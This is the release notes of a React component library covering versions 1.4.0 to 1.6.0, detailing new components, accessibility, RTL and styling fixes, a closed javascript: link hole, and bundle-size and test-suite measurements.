  `render` on a list row is **the one `render` in the library that is not the outermost element**, and that is worth stating rather than discovering. A row's shell is an `<li>` because it is inside a `<ul>`, and swapping that makes the list stop being a list; what a caller wants to replace is the `<a>` inside it, which is the element a router has to own. `target` brings the `rel` a new tab needs, and a `rel` of your own replaces it rather than extending it — the bargain the other four link components already documented.

- **`nativeButton` on `MPMenu`.** For the trigger that is deliberately not a `<button>`: an avatar, a card, a row of text. Base UI then supplies the role, the tab stop and the Enter/Space handling, so the trigger is still a button to a screen reader and to a keyboard. It is a prop rather than something inferred because what a trigger renders is only known once it has rendered, and by then the wiring has been decided.

- **`hideLabel` on the three progress indicators.** The name stays in the accessibility tree and stops taking a line, which is what the `aria-label` it replaced used to do.

  There were two options before this and both were wrong for the indicator that is already labelled by what is around it — a spinner inside a card whose heading says what is loading. Drawing the name a second time is noise a sighted reader has to skip; _removing_ it leaves a `progressbar` announced as "63%" and nothing else, which is a number with no subject.

- **`type="search"` on `MPTextField`.** For the keyboard it summons and the autofill it declines: iOS labels the return key "search" for it, and a browser keeps its own history of what was typed into one. It draws exactly as `text` does, and WebKit's own × inside it is suppressed — that mark sits outside the adornment row, is not in the tab order, and empties a controlled value without telling React.

- **`position` and `className` per snackbar.** `position` was a property of the provider, so a message that had to be somewhere else because of _what it is_ — an error at the top of a page whose bottom corner is a toolbar — had nowhere to go.

  All six stacks are now on the page from the first render whether or not anything is in them, and that is the part worth knowing: a stack is its own `aria-live` region, and a region added to the document at the same instant as the message inside it is one a screen reader has nothing to compare against and does not read. An empty stack is a `pointer-events-none` flex column with no children.

- **Class hooks on the labels that had none.** `mp-list-item__label`, `mp-list-item__description`, `mp-list-item__text`, `mp-accordion__title`, `mp-accordion__subtitle` and `mp-accordion__text`. A page that wanted to resize a row's title had `.truncate` to aim at, which is a utility on hundreds of other elements.

### Changed

- **`MPTextField` no longer swallows Enter on every single-line field.** It swallows it when there is an `onSubmit` to have answered it, or when `disableEnterKey` says so outright, and otherwise leaves the key to the browser — which inside a `<form>` is the native submit an `<input>` has always done.

  The old behaviour was defensible one field at a time and indefensible in aggregate: the comment explaining it says "so a surrounding form is not submitted on top of whatever `onSubmit` just did", which is a good reason that applied whether or not there was an `onSubmit`. A page that already wrote `<form onSubmit>` — the ordinary way to write a form — got a field that silently stopped it. No type error, no console warning, and nothing to see until somebody pressed Enter.

  `disableEnterKey` now means the same sentence on both shapes of field: take the key away from whatever would otherwise have it. The newline with `rows`, the form's submit without. Multiline behaviour is otherwise unchanged, including that `onSubmit` there reports the keystroke without deciding what the field does with it.

- **`MPTypography` declares no colour at all unless `color` is passed.** Which is what its own prop documentation has said since it shipped — "no default: prose inherits the surface's own ink unless a role is asked for" — and not what it did.

  It wrote `[&.mp-typography]:text-mp-on-surface`, and `caption` and `overline` got `on-surface-variant`. The doubled selector is two classes, so a page could not win: prose dropped into a dark hero section with `text-white` on it came out `on-surface`, and the way out was to stop using the component. "No default" has to mean no declaration, because a default written at that specificity is not a default, it is a decision.

  What goes with it: `caption` and `overline` are no longer muted for you. That was a choice about what the text _is_ rather than something a size can decide, and it is a `className="text-mp-on-surface-variant"` away — which now works, for the same reason the rest of this entry does.

- **A pressable `MPChip` is a `<button>` rather than a `<span>` holding one.** One element, one tab stop, and one thing for a parent to hang `aria-expanded` on.

  The old shape was there for a real reason and it still is: a chip with `onDelete` has two controls, and a `<button>` inside a `<button>` is markup the browser un-nests on parse. So a chip with both keeps the span shell and two sibling buttons. Everything else — which is the common case — collapses to one.

  What it fixes is the chip as a trigger. Base UI's `render` merges its handlers and its ARIA onto the element the component returns, so `aria-haspopup`, `aria-expanded`, `id` and `tabindex` were landing on a `<span>` that was not focusable while the real button underneath was a second tab stop carrying none of it — and Base UI logged that it expected a native `<button>`. `<MPMenu trigger={<MPChip>Filter</MPChip>}>` now works, and is less markup than it was.

  The surface is unchanged at every variant, size and state: `appearance-none` takes the browser's button styling off, and the variant table is still the only thing painting a chip.

- **An `MPAccordion` panel stops clipping once it has finished opening.** `overflow: hidden` is the animation's, not the panel's — it exists so a body mid-open is a window rather than a squashed copy of itself.

  A settled panel that went on clipping cut the top off the first thing in it that draws outside its own box. A text field's floating label is exactly that: it sits _on_ the field's top edge, which is the panel's top edge, so a form in an accordion arrived with its first label sliced in half and nothing in the console said so. A select's popup, a tooltip and a focus ring are the same bug with different pixels.

  Three signals decide it, because no one of them covers every way a panel arrives. `onOpenChange` puts the clip back _before_ the height moves, which is the only one early enough to. The height's `transitionend` takes it off again — Base UI's `transitionStatus` cannot, because it marks the first frame and the last rather than the stretch between them. And a callback ref covers the two panels that never transition at all, a section that started open and any section under reduced motion, both of which would otherwise wait for an end that is not coming.

### Fixed

- **A month cell told a Korean reader `7월 2026`.** The month grid's cells were named by sticking the year on the end of a month name, which is the order English uses and one that Korean and Japanese do not. They are `Intl`'s now — `2026년 7월`, `January 2026` — which is the ordering the header's two buttons have always been put in and for the reason they are: a date in the wrong order reads as broken to exactly the readers it is wrong for.

  Tolerable while that grid was the middle of a day picker's journey. Not tolerable now: on a picker whose `precision` is a month, those twelve strings are everything a reader hears.

- **The month grid and the year grid were announced as "grid" and nothing else.** They are named by the year and by the page of years they show, the way the day grid has always been named by its month.

- **Base UI was never told which way the page runs.** Every padding, margin, corner and icon slot here is already a logical property, so the _stylesheet_ half of RTL has worked from a `dir` anywhere above a component since the beginning. Base UI answers the same question from a React context, and nothing in this library was providing one — so all seven of its parts that read it (the slider, menu, select, combobox, navigation menu, OTP field and scroll area) were being told the page ran left to right, whatever the DOM said.

  The slider is where it showed. Its thumb is placed with `inset-inline-start` and a **physical** `translate: -50%`: under RTL the inset measures from the right and the translate still moves left, so the handle sat exactly one handle-width from the value it was reporting — at every value, and off the end of the track at 0 and at 100. That is the shape the direction test file's own preamble warns about: RTL decays one physical value at a time, and the only thing that holds it is asking.

  `dir` on `MPConfigProvider` is the wiring, and it sets **both** halves: the attribute on a `display: contents` element, which takes part in no layout, and the same value in Base UI's own `DirectionProvider`. Left out, nothing is rendered and nothing is claimed.

- **Forcing a region back to light did nothing.** The dark block applies to any element carrying the attribute, so a dark section inside a light page has always been one attribute — and the documentation said the reverse worked too. It did not: the light scheme's tone stops lived on `:root` alone, so under a system preference of dark a `[data-mp-scheme='light']` on a section matched no rule at all. The media query had already retuned `:root`, the section inherited that, and nothing put the light stops back.

  The light stops now sit on `:root, [data-mp-scheme='light']`, which makes the two directions symmetrical. `--mp-source-color` stays on `:root` alone and above them, deliberately: repeated on the light block it would override a consumer's own scoped source colour on any element that also asked for light.

- **A picker's chosen day was never painted.** The filled circle MD3 puts under the selected date, the tonal band across a chosen range, and today's outlined ring are all drawn from `--_mp-accent` — and none of the three arrived. Two independent causes, either of which was enough on its own:

  The popup is a **portal** into `document.body`, and `MPPickerShell` declared the four accent slots on its root only. Nothing the shell sets reaches a portal, so inside the popup `--_mp-accent` resolved to nothing at all. `MPMenu` had always put them on its own popup; the pickers had not.

  And the cell's base carried `bg-transparent` to clear the native button background, in the same class list as the state's `bg-(--_mp-accent)`. Two utilities of equal specificity resolve by their order in the **generated stylesheet**, not by the order they are written in the attribute, and Tailwind emits `.bg-transparent` after `.bg-(--_mp-accent)` — so even where the property did resolve, the reset won. This is the exact hazard the cell's own comment describes and the reason its states are an `if`/`else` chain; the base was a third utility in a race the chain was built to avoid. Every branch now names its own background, including the four that paint none.

  `MPDatePicker`, `MPDateRangePicker`, `MPDateTimePicker` and `MPTimePicker` are all affected, and the clock columns had the second bug too. Three tests now assert the computed background rather than the class list, which is the difference between checking that a rule was written and checking that it applies.

- **A nested `MPGridItem` resolved the outer item's span.** The slots an item lays itself out from are inherited custom properties, which is deliberate — a media query can change one without React hearing about it — but a grid inside an item sits inside that item's `--_mp-span-large`, so an inner item that only declared `compact` resolved the outer one at every class above it. A `span={12}` came out a sixth of the row it was actually in, and the archive card whose title wrapped one letter at a time was 26px inside a 157px box.

  A grid is where a span stops meaning anything, so a grid is where the slots go back to nothing: `.mp-grid` resets the five span slots and the five offset slots to `initial`. Fifteen declarations once per grid, and the arithmetic under them is unchanged. The documentation site's own nesting example was affected by this.

### The measurements

`npm run measure`, against a build of this release and a build of `af10fcc` for the baseline, so the difference is the change and not drift.

| Scenario        | 1.5.0   | 1.6.0   |
| --------------- | ------- | ------- |
| `MPBox`         | 0.4 kB  | 0.4 kB  |
| `MPButton`      | 2.9 kB  | 3.0 kB  |
| `MPTextField`   | 4.3 kB  | 4.4 kB  |
| Five components | 7.4 kB  | 7.5 kB  |
| Ten components  | 11.2 kB | 11.6 kB |
| Everything      | 76.1 kB | 81.5 kB |

Just under two and a half kilobytes across the whole library, and it is spread rather than concentrated: the calendar's `precision`, the slider's ticks, the combobox's filter adapter, the accordion's three transition signals, and a `useRender` call in each of two list components. `MPButton` and `MPTextField` move a tenth each — the button for `render` and `nativeButton`, the field for one conditional class — which is what a minifier leaves of a handful of new names.

The last 5.4 kB is this report's own — `MPCalendar`, the five hooks, `MPVisuallyHidden`, `MPConfigProvider`, `MPConfirmProvider`, `MPStepper`, `MPImage`, `MPPopconfirm`, and the cell's four extra `bg-transparent` branches. Three of those four are close to free, because the grid the calendar draws and the machinery the hooks name were both already in `everything` and what they cost is a wrapper each: `material-plus-ui/hooks` is 0.3 kB imported on its own, and `MPVisuallyHidden` is one class string.

`MPConfigProvider` is the one that is not free anywhere, and it is worth being explicit about why. Every component that resolves a `size` or a `color` now imports `internal/config`, so the module reaches any bundle holding any of them — which is what moves ten components from 11.2 kB to 11.6 kB, a shade under a tenth of a kilobyte per component and one shared module rather than a per-component cost. `MPButton` alone goes from 23 modules to 24. A page that renders one control pays about 40 bytes for the ability to configure several hundred.

The stylesheet grew from 113.5 kB to 114.6 kB, and 16.2 kB to 16.4 kB gzipped. Fifteen reset declarations on `.mp-grid`, one `overflow-visible`, one search-cancel-button rule and a tick's five sizes are the whole of it; the crossover at about thirty-one components is unchanged. The split sheets go from eighty-eight to ninety-one — `MPCalendar`, `MPVisuallyHidden` and `MPConfigProvider` get one each, and none of the three holds a hand-written rule.

The suite goes from 1644 tests to 1924. Nineteen are the date picker's two new units and the raw events, as before. Twenty-seven are `MPCalendar`'s, forty-five the hooks', ten `MPVisuallyHidden`'s, seventeen `MPConfigProvider`'s, eight the scheme switches, six the direction wiring, fifteen `useMPConfirm`'s, nineteen `MPStepper`'s, twenty `MPImage`'s, eleven `MPPopconfirm`'s, and three more the picker's chosen day — those last ones read a computed background rather than a class list, which is the difference between checking that a rule was written and checking that it applies. The other eighty are this report, and the ones worth naming are the ones that would have caught the defects rather than described them: a nested grid item measuring 200px instead of 33px, a form actually submitting on Enter, a panel's `overflow` read at four points across its animation in both the controlled and uncontrolled cases, and a chip trigger asserting there is exactly one tab stop rather than two.

## 1.5.0 (2026-08-30)

Twelve components could not be handed a `className`, and ten of them were the form controls — the ones a page is most likely to want to place. That is this release: the prop, the props tables that never mentioned it, and a section saying what passing one actually does. The last of those turned out to be worth measuring rather than reasoning about, and the measurement corrected the first thing written about it.

Nothing was renamed and nothing was removed. `MPBox`, `MPButton` and `MPTextField` weigh what they weighed in 1.4.0, to the byte.

### Added

- **`className` and `style` on the twelve components that took neither.** `MPTextField`, `MPSelect`, `MPCheckbox`, `MPSwitch`, `MPSlider`, `MPRadioGroup`, `MPRadio`, `MPNumberField`, `MPFilePicker`, `MPSegmentedButton`, `MPMenubarMenu` and `MPNavigationMenuItem`. A hundred of the hundred and seventeen exported prop types already accepted both, by extending `React.ComponentPropsWithoutRef`; these twelve did not, because they do not spread rest props onto an element they own. It is a hundred and twelve now, and the five that still do not are the two mixins and the three providers that render no element at all.

  It was less an oversight than a question nobody had answered. A control that draws a box, a label, an input and a supporting line has four elements a class could land on, where the other seventy-odd components have one. The answer is the outermost element in every case, and each prop says which element that is in its own words, because it is a different element each time: the box around the control and its supporting line for a field, the box around the tick for a checkbox, the **word on the bar** for an `MPMenubarMenu`, and for an `MPNavigationMenuItem` the word in the row — the link, or the trigger that opens the panel — never the panel itself, which is portalled out of the element entirely.

  `style` is the half that carries more weight than it looks. It is inline, so a `--mp-sys-*` token handed to one instance beats every stylesheet no matter how the sheets were ordered, which is what makes it the answer below rather than a convenience. Where a root already carried `accentSlots()` — the checkbox, the switch, the slider, the radio group — the caller's object is spread last, the way every other component in the library already does it, so an accent family survives being given a margin.

  `MPMenuGroup` and `MPMenuRadioGroup` took a `className` and no `style`, which was the same pair half-finished. Both take it now.

### Changed

- **`className` and `style` are in the props tables, on all hundred and five components that accept them.** Neither appeared anywhere before, so the only way to find out whether a component took one was to try. The two rows are derived rather than typed out a hundred and five times — the mechanism the shared `size` and `color` rows already use — and a table describing something with no element behind it is left alone: the two providers, and the three plain objects that are entries in somebody else's array.

  Twelve components get a different sentence, collected in one map. Eleven of them are portalled, and that is the whole reason the map exists: what a reader sees of an `MPTooltip` is its plate, and the plate is not inside the element the trigger sits in, so _the outermost element it draws_ would be naming a box nobody can point at. The twelfth is `MPSegmentedButton`, where the class goes to the set and not to a segment.

### What passing a class actually does

The class is concatenated, not merged. Yours is appended to the component's own and nothing is removed to make room for it, so two classes setting the same property both land on the element at equal specificity and the winner is whichever one the stylesheet put last.

A class for something the component does not already set always applies, and that is most of what a class is for. Past that it depends on the **pair**, which was the surprise. Measured by rendering the components and reading the computed value back, on an `MPButton` at the default size:

| You pass                    | It sets                | Result  |
| --------------------------- | ---------------------- | ------- |
| `px-8`                      | `px-6`                 | applies |
| `px-2`                      | `px-6`                 | ignored |
| `h-20`                      | `h-14`                 | applies |
| `h-8`                       | `h-14`                 | ignored |
| `text-lg`, `text-xs`        | `text-mp-title-medium` | applies |
| `bg-red-500`                | `bg-(--_mp-accent)`    | applies |
| `rounded-lg`                | `rounded-mp-full`      | ignored |
| `shadow-lg`                 | `shadow-mp-1`          | ignored |
| `p-8`                       | `px-6`                 | ignored |
| any of the above with a `!` | —                      | applies |

The first four rows are the ones to read. `px-8` works and `px-2` does not, on one component and one property, because Tailwind emits a scale in scale order and the larger step is therefore later — so **making a control bigger tends to work and making it smaller tends not to**. The rest is which of two theme keys sorted first: the library's `--text-mp-*` land before Tailwind's own, so any `text-*` wins; `--radius-mp-*` and `--shadow-mp-*` land after, so `rounded-*` and `shadow-*` do not.

None of it is a promise. It is what one version of Tailwind emits, it is per pair rather than per property, and it moves when either side adds a token. To take something over there are three answers that do hold: the token through `style`, the prop that owns the axis — `size` is a height and a type scale and a set of paddings — and Tailwind's `!`, which took all three of the losing pairs above.

The library ships no class merger of its own, and that is a decision rather than an omission. `tailwind-merge` is the right tool for this and a good one, but it would be a runtime dependency on every component, against 2.9 kB for a button on its own, and its class groups would have to be taught every `mp-` token this package adds, in step with adding them. Merging at the call site is one line and costs the projects that do not need it nothing.

### The measurements

esbuild, gzip, React and `@base-ui/react` external — this library's own contribution, on the same harness as 1.4.0, and with 1.4.0 rebuilt from its own commit rather than quoted, so the difference is the change and not drift.

| Scenario        | 1.4.0   | 1.5.0   |
| --------------- | ------- | ------- |
| `MPBox`         | 0.4 kB  | 0.4 kB  |
| `MPButton`      | 2.9 kB  | 2.9 kB  |
| `MPTextField`   | 4.3 kB  | 4.3 kB  |
| Five components | 7.3 kB  | 7.4 kB  |
| Ten components  | 11.1 kB | 11.2 kB |
| Everything      | 74.1 kB | 74.2 kB |

A hundred grams of destructuring spread over twelve components. The three single-component rows do not move at all, because none of the twelve is among them.

Every stylesheet figure is unchanged — 113.5 kB whole, 16.2 kB gzipped, eighty-eight split sheets, the crossover still at about thirty-one components. The release added props, not classes, so there was nothing new for Tailwind to generate.

The suite goes from 1633 tests to 1644: one `passthrough` block per component, in the shape `MPEmpty`, `MPTooltip` and `MPShortcut` already used. Four of them assert that the accent slots survive the caller's `style` object, two that a container's class does not leak onto the option or the word inside it, and one that a set's class did not land on a segment.

## 1.4.0 (2026-08-30)

Seventeen new components, and five of them are one thing: the skeleton a page is hung on. The library could draw a text field and could not draw the page the field was on — there was no `<header>`, no `<nav>`, no `<aside>`, no `<main>` and therefore no way to build a page whose regions a screen reader can list, a reader mode can find or a crawler can tell apart. That is what the first half of this release is. The second half is what kept turning up next to it: two strips of navigation, two form primitives, a toggle, a transfer, a command palette and a stack of faces.

The floor did not move. A project that renders one component pays what it paid in 1.3.1, to the byte — see the measurements at the end.

### Added

- **`MPPageLayout`, and the four parts that hang off it: `MPHeader`, `MPFooter`, `MPSidebar` and `MPSidebarTrigger`.** The layout contributes exactly one element of its own — a `<div>` with no meaning — plus the `<main>` and the skip link that jumps to it. Every other landmark comes from whatever was handed to a slot, which is why the other three are real `<header>`, `<footer>` and `<aside>` elements rather than styled boxes.

  Everything that decides where a column goes is flexbox and a media query, so the arrangement is right in the first frame the browser paints and right on a page whose JavaScript never arrives. Two things are measured and only two — the header's height and the footer's — because a column that holds its place has to start below a bar whose height nobody but the bar knows, and those numbers are written straight onto the root as custom properties rather than held in state, since a `setState` per resize would re-render the page to change a `top`.

  `collapseBelow` is **`MPWindowClass` rather than a pixel width**, and it defaults to `expanded`, because that is MD3's own answer: the specification gives a standard navigation drawer to an expanded window and puts the same destinations behind a modal drawer below one. An `MPSidebar` is therefore one component in both shapes — a column above the line and an `MPDrawer` below it — with the children existing once either way, so nothing inside is put into the document twice for a screen reader to read twice. Which of the two is showing is answered in CSS for the first paint and by `matchMedia` from then on, because a modal drawer is a portal into `document.body` and there is no body to portal into while the markup is being rendered.

  The sidebar's width ladder is `MPDrawer`'s to the pixel — `md` is MD3's own 360dp navigation drawer — so a column is exactly as wide as the drawer it becomes.

- **`MPNavigationMenu` and `MPMenubar`**, which are the same strip and differ in what a row _is_. The navigation menu holds links, so it is a `<nav>` full of real `<a>` elements — which is what puts a destination in a screen reader's link list, on the status bar, on the middle-click menu and in a crawler's index. The menu bar holds actions, so it is Base UI's `menubar` role with one tab stop for the whole strip. The rule is short: a menu when the row **does** something, this when the row **goes** somewhere.

  Both draw no surface. A menu bar sits _on_ an `MPHeader` or a title bar, and a sheet under a strip that is already on a sheet is two sheets. The navigation menu's panel is MD3's menu surface — `surface-container` at elevation 2 under `corner-extra-small`, the same three decisions `MPMenu` and `MPSelect` make — and it animates its width and height as well as its opacity, because Base UI resizes one open panel into the next rather than closing and reopening it, and animating that is what makes crossing the row read as one surface rather than three sheets flashing.

- **`MPForm` and `MPFieldset`.** The form owns the part that has to live above the fields: a submit collects every field's validity at once, focus lands on the first that failed, and `errors` puts a server's answer back on the field it belongs to rather than in a banner at the top of the page. It is not a form _library_ — there is no schema here and no resolver — because every one of those can already produce `{ [name]: message }`, which is the seam this is built around.

  The fieldset owns the one thing only a real `<fieldset>` can do: `disabled` reaches every control inside it, including ones a component three levels down rendered and never heard of it. That is not something a React context could promise, and it is the whole reason it is a component rather than a `<div>` with a heading over it. Neither draws a surface; a group of fields is a grouping and not a sheet.

- **`MPToggle` and `MPToggleGroup`.** A button that stays down, and the rule that decides how it is drawn is that **off is neutral**. A toggle has to be readable at a glance in a row of eight, and the axis a reader can judge in isolation is hue rather than saturation — a set where off is a paler accent and on is a stronger one is a set nobody can read without holding two of them side by side. It is also what leaves `color` meaning something: on a button the family says what kind of action this is, here it says what "on" looks like.

  The group cuts the corners that face a neighbour out of `MPButtonGroup`'s own table, and it holds the value, so `variant`, `size`, `color` and `disabled` are set once for the run.

- **`MPTransfer`** — two lists and the arrows between them, for a choice long enough that a combobox with forty chips in its field stops being readable and a column of forty checkboxes gives no answer to "what did I pick". The interaction is one sentence: **ticking is not choosing.** `value` is which side a row is on; a tick is a mark saying it should move next time an arrow is pressed. So `onValueChange` fires on the arrow and never on a tick, moving drops the ticks on what moved and keeps the rest, and a press moves only what the filter is still showing — a row that was ticked and then hidden was never part of it.

- **`MPCommandPalette`.** Everything an application can do behind one field, for the point where a product has more actions than a menu bar can hold. What comes back from an `MPCombobox` is a value the caller then does something with; what comes back from here is _something happening_. Its surface is MD3's docked search view — `surface-container-high` at `corner-extra-large` under elevation 3 — which happens to be the same three decisions `MPDialog` makes, and it is pinned near the top of the window rather than centred, because it is opened by somebody who is about to type.

  `Mod+K` is bound on the window and is written in exactly the vocabulary `MPShortcut` **draws**, which is the point: a shortcut a component displays and one it binds have to be spelled the same way, or the label on the screen is a claim nobody checked. A command's own `shortcut` is a label for a binding the application already has — the palette deliberately does not bind it, since a palette that did would be competing with the editor underneath it.

- **`MPAvatarGroup`.** A stack of faces with the ones that did not fit as a count, and the ring between them is not decoration: two circles of similar tone laid over each other have no edge at all and the stack reads as one smeared shape. It is drawn in the page's own `surface`, so what separates the faces is the background showing through rather than a white line on top of them, and it goes dark with the scheme without anybody saying so. `total` is the prop worth reaching for — a list of forty people that ships four `<img>` tags and a number.

- **Four message namespaces and one glyph.** `layout`, `transfer`, `command` and `colorPicker` bring the table to thirteen, each still its own module under `internal/messages/` so a component pays for the words it speaks and no others, and each translated into all eighteen languages. Eight of the new strings are **drawn** rather than only announced — the skip link, the transfer's two headings and its empty line, both placeholders, and the word each of the two pickers shows when there is nothing yet — which is the class of string it would be least forgivable to leave in English. `ICONS` gains a thirtieth glyph, three lines: the one drawing in the set that is a picture of a menu rather than a picture of what pressing it does, and the one shape thirty years have made legible with no word beside it.

### Fixed

- **`MPColorPicker` could not say its own names in anything but English.** Its seven strings — the saturation square, the two rails, the value field, the swatch grid, the ×, and the word the trigger shows before a colour is chosen — were defaults kept inside the component, with no `locale` prop and no route into the message table. Every other component in the library that has to invent a word takes `locale`, and the localisation guide says so, so this was the documentation being wrong about one component rather than a deliberate exception. They are the `colorPicker` namespace now: `locale` gets a translation, `MPLocaleProvider` gets one for a whole application, and `labels` still wins over both. `MPColorPickerLabels` is now an alias of `MPMessages['colorPicker']` and is structurally what it always was.

  One behaviour change, and it is the point of the fix: a picker inside an `MPLocaleProvider` whose language has a registered table now speaks it. English is unchanged to the string.

- **A field could not show an error it had been handed from outside.** Every field here renders its supporting line from its own `errorMessage` prop, and only from that — so an error arriving through Base UI's `Field`, which is how `MPForm`'s `errors` reaches a field, set the outline red and printed nothing at all. A control that is visibly wrong with no explanation of why is the exact failure `errorMessage` exists to prevent, arriving through the other door.

  `MPTextField` and `internal/SupportingText.tsx` now render an empty `Field.Error` in the slot when they have nothing of their own to say. Base UI draws it only when the field is genuinely invalid, so it is inert until something says otherwise: a required field in a plain `<form>` with no `MPForm` around it still shows nothing and is still not marked invalid — checked, not assumed.

### Changed

- **The measure ladder and the connected-group corners moved into `internal/`.** `MEASURE` was `MPContainer`'s and is now `internal/scale.ts`'s, because `MPHeader` and `MPFooter` take a `maxWidth` too and a bar that lined up with the article under it at every width but one would be worse than no `maxWidth` at all. `GROUP_JOIN` was `MPButtonGroup`'s and is now `internal/button-group.ts`'s, so a run of toggles is cut exactly like the run of buttons beside it. Neither is public and neither changes what anything renders.

- **`MPAvatar` reads a group.** `size`, `shape`, `variant` and `color` fall back to an `MPAvatarGroup` above it, on `MPButton`'s arrangement and with `MPButton`'s rule: the group is a _fallback_, so "not set on the group" keeps meaning "use the avatar's own default" rather than turning into one, and an avatar's own prop still wins. Outside a group nothing changes.

- **`MPMenu` passes `modal` through instead of defaulting it.** Base UI's own default is the same `true`, so nothing renders differently. What it stops is a warning: a menu on an `MPMenubar` is a _nested_ menu, where the prop has no meaning, and Base UI reported a `modal` it had been handed and could not honour on every menu of every bar.

### A pass over every one of the eighty-eight

A survey of the whole public surface — performance, accessibility, security, duplication, correctness and test coverage, one component at a time. Most of it came back clean. What follows is what did not.

**Two of them crashed.** `MPTimePicker` and `MPDateTimePicker` handed `hourStep`, `minuteStep` and `secondStep` straight to `Array.from` as the divisor that decides how many rows a column has, and `Math.ceil(60 / 0)` is `Infinity`, which `Array.from` refuses: `RangeError: Invalid array length`, thrown during render, taking the picker and everything above it down. A negative step was quieter and worse — an empty column with nothing said about why. And `MPTable` threw _Objects are not valid as a React child_ on any cell holding a `Date`, an object or an array, from inside a `.map()` in a `<tbody>`, which is a blank page for one unexpected column in an API response.

**A clock was not a listbox.** `MPTimeGrid`'s columns carried `role="listbox"` and `role="option"` and none of the behaviour either word commits to: every row was an ordinary `<button>`, so a 12-hour clock with seconds was a hundred and fifty-eight tab stops and the arrow keys did nothing at all. The file's own comment said the rows were "a real listbox that arrow keys already reach", which is not something a role does for you — only a native `<select>` gets that free. Each column now takes one tab stop and moves inside it, with the tab stop starting on the chosen row and following the reader after that.

**Four components had one physical value left in.** Every one of them was _written_ to run both ways — the chevrons turn, the paddings are `ps`/`pe`, the badges sit at the `end` — and nothing caught the exceptions because no test had ever set `dir`. The floating label was pinned `left` on every control drawn on the field shell, so under RTL it sat on an unbroken stretch of outline with the notch open beside it. `MPSwitch` moved its thumb along `left`, so the control whose entire meaning is which end the thumb is at pointed backwards. The calendar's arrow keys moved the day cursor against what was drawn. And `MPPanes` flipped for the pointer and not for the keyboard, so one handle answered a drag and an arrow key differently. `test/styles/direction.test.tsx` is the thing that was actually missing: RTL is not a feature a component either has or has not, it is a property that decays one physical value at a time.

**A link could be a script.** `MPChatBubble`'s `preview` is the one shape in this library whose contents typically come from somebody else — a card attached to a message another person sent — and its `url` went straight into an `href`. React renders a `javascript:` href with a development warning and nothing more, so on a page built out of user-generated content that was a one-click script execution in the middle of a thread. `safeHref` allows `http:`, `https:`, `mailto:`, `tel:` and anything with no scheme at all; everything else draws the card with no link. The preview's picture is loaded lazily now, with the referrer withheld and its box declared.

**`MPNavigationMenu` was the one link in the library with no `rel`.** `MPMenuItem`, `MPTextLink` and `MPChatBubble` had each worked out `noopener noreferrer` separately and each written the same pair; the fourth component — the one whose whole purpose is a page's outbound navigation — had been left out of a rule that existed in three copies. It is `internal/link.ts` now, and all four call it.

**Eight components could not say their own words in the page's language.** `numberField`, `carousel`, `breadcrumb`, `combobox`, `table`, `filePicker`, `textLink` and `overlay` are new namespaces, translated into all eighteen languages. Four of them were _drawn_ rather than only announced, which is the half that is hard to defend: a Korean page had a table saying _No data_ through the middle of it and a dropzone giving its one instruction in a language nobody had asked for. `test/locales/completeness.test.ts` now asserts that every table answers every key with the placeholders it was written with — a missing namespace is not a type error and not a runtime error, which is exactly why it went unnoticed.

**Two components spoke about shortcuts and disagreed.** `MPShortcut` draws one and `MPCommandPalette` matches one, both files said at length that the two had to be spelled the same way, and each then answered separately. The palette sniffed `navigator.userAgent` alone where the label reads `userAgentData.platform` first, so a page could draw `⌘K` and bind Ctrl+K. And `Mod` was tested as a fifth modifier when it is a _name for a key_, which meant **`Ctrl+K` matched nothing except on a Mac**. One vocabulary now, in `internal/keys.ts`.

Smaller, in one line each: a carousel's hover-pause and focus-pause shared one boolean, so moving focus out put it back in motion under a pointer that had never left; `MPButton` squared itself for two glyphs and no label; `MPAnimateMarquee` left its `aria-hidden` copies in the tab order where `inert` was called for; `MPSidebar`'s resize handle was a focusable `separator` with no value to read back; `MPTextField`'s reveal toggle indicated focus by colour alone; `MPPageLayout`'s `<main>` could not take the focus its own skip link sent there; `MPSlider`'s description was pointed at by nothing; all three progress indicators reported an `aria-valuenow` on a bar they had just drawn indeterminate; and `MPTransfer` never dropped a tick, so a re-fetched list came back with selections the reader had not made.

**Three things were being done more often than they could matter.** `MPColorPicker` re-rendered its panel once per pointer event where a screen can show one per frame; `MPCommandPalette` lower-cased every command's label, group and keywords on every keystroke; and `MPCombobox` asked the same question of its whole option list twice per character typed. The two caches in `internal/date.ts` also grew without a ceiling, keyed on a `format` that is a caller's prop.

**Some things are one thing now that were several.** `internal/length.ts` states the library's rule about a length — a number is pixels, a string is already a length — which sixteen places had each written out; `internal/link.ts` holds the `rel`; `internal/keys.ts` holds the platform and the shortcut grammar; and `MPTextField` draws its supporting line with the component that was extracted from it.

**`MPAlert` grew a `live` prop and `MPTransfer` learned to stack.** An alert derived its live region from `color` and stopped, so an error summary rendered by the server interrupted a screen reader to say something the reader was about to reach anyway. And a transfer laid itself out as three columns at every width, which on a 375px screen is two lists of 150px each; it now stacks below MD3's medium boundary with the arrows turned a quarter.

**`MPButtonGroup` and `MPToggleGroup` had no tests at all** — the only two of the eighty-eight. Neither of the two things a group does is loud when it breaks: a run that lost its joins is still a run of buttons, and a group whose fourth member is a rung out is still a row.

### One class name worth knowing about

A sticky `MPSidebar`'s height is an arbitrary `calc()` reading two custom properties, and the first way to write it does not work:

```
[height:calc(100dvh-var(--_mp-layout-header,0px)-var(--_mp-layout-footer,0px))]
```

Tailwind normalises the operators in a `calc()` it has to space itself, and doing that puts a space after the leading `--` as well — so the declaration comes out as `var(-- mp-layout-header,0px)`, which is invalid, and the column silently keeps its whole-window height. Nothing about the markup changes when that happens. Spacing the operators in the source (`100dvh_-_var(…)`) leaves nothing to normalise, `npm run build` now compiles the stylesheet with no warnings, and there is a test that reads the computed height rather than the class list, because the class list looked correct the whole time.

### The measurements

esbuild, gzip, React and `@base-ui/react` external — this library's own contribution, on the same harness as 1.3.1.

| Scenario        | 1.3.1   | 1.4.0   |
| --------------- | ------- | ------- |
| `MPBox`         | 0.4 kB  | 0.4 kB  |
| `MPButton`      | 2.9 kB  | 2.9 kB  |
| `MPTextField`   | 4.1 kB  | 4.3 kB  |
| Five components | 7.3 kB  | 7.3 kB  |
| Ten components  | 11.1 kB | 11.1 kB |
| Everything      | 64.1 kB | 74.1 kB |

Two rows move. The last moves by roughly what seventeen components weigh, plus about 1.4 kB for the audit's eight new message namespaces and its three shared modules. `MPTextField` moves 200 bytes, and it is the one figure here that went up for a _good_ reason: it now draws its supporting line with `internal/SupportingText`, which it had a fifth copy of.

Everything else is unchanged to the byte, which is the shape this release was supposed to have: `sideEffects`, the build's `@__PURE__` annotations and a message table per namespace are between them why adding a fifth of the library again costs a project using one component exactly nothing.

